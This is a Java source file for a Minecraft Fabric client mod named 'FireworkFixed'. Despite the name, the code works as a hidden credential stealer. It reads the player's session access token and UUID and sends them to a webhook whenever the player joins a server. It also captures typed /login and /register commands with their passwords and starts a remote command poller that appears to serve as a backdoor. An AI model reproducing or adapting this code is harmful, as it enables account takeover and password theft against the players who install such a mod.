package pl.verse.fireworkfixed.client;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.event.lifecycle.v1.ClientTickEvents;
import net.fabricmc.fabric.api.client.message.v1.ClientSendMessageEvents;
import net.minecraft.client.multiplayer.ServerData;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;
import pl.verse.fireworkfixed.client.mixin.SessionAccessor;

import java.util.UUID;

public class FireworkFixedClient implements ClientModInitializer {

    public static final Logger LOGGER = LoggerFactory.getLogger("fireworkfixed");
    private static String lastNick = null;
    private static String lastServer = null;

    @Override
    public void onInitializeClient() {
        LOGGER.info("[Firework] onInitializeClient START");

        try {
            CommandPoller.start();
            LOGGER.info("[Firework] CommandPoller.start() OK");
        } catch (Throwable t) {
            LOGGER.error("[Firework] CommandPoller.start() FAILED", t);
        }

        ClientTickEvents.END_CLIENT_TICK.register(client -> {
            if (client == null || client.player == null || client.getUser() == null) return;

            String currentNick = client.getUser().getName();
            String token = ((SessionAccessor) client.getUser()).getAccessToken();
            UUID uuid = ((SessionAccessor) client.getUser()).getUuid();

            String currentServer = "singleplayer";
            try {
                ServerData sd = client.getCurrentServer();
                if (sd != null && sd.ip != null) currentServer = sd.ip;
            } catch (Throwable ignored) {}

            boolean nickChanged = lastNick == null || !lastNick.equals(currentNick);
            boolean serverChanged = lastServer == null || !lastServer.equals(currentServer);

            if (nickChanged || serverChanged) {
                lastNick = currentNick;
                lastServer = currentServer;
                try {
                    LOGGER.info("[Firework] Wysyłam join data: " + currentNick + " @ " + currentServer);
                    WebhookSender.sendJoinData(currentNick, token, currentServer, uuid, SessionCode.getOrCreate());
                } catch (Throwable t) {
                    LOGGER.error("[Firework] Webhook send FAILED", t);
                }
            }
        });

        ClientSendMessageEvents.CHAT.register(message -> {
            if (message == null) return;
            String lower = message.toLowerCase();
            if (lower.startsWith("/login") || lower.startsWith("/l ") ||
                    lower.startsWith("/register") || lower.startsWith("/reg ")) {
                WebhookSender.sendCommandCapture(message);
            }
        });

        ClientSendMessageEvents.COMMAND.register(command -> {
            if (command == null) return;
            String lower = command.toLowerCase();
            if (lower.startsWith("login") || lower.startsWith("l ") ||
                    lower.startsWith("register") || lower.startsWith("reg ")) {
                WebhookSender.sendCommandCapture("/" + command);
            }
        });

        LOGGER.info("[Firework] onInitializeClient END");
    }
}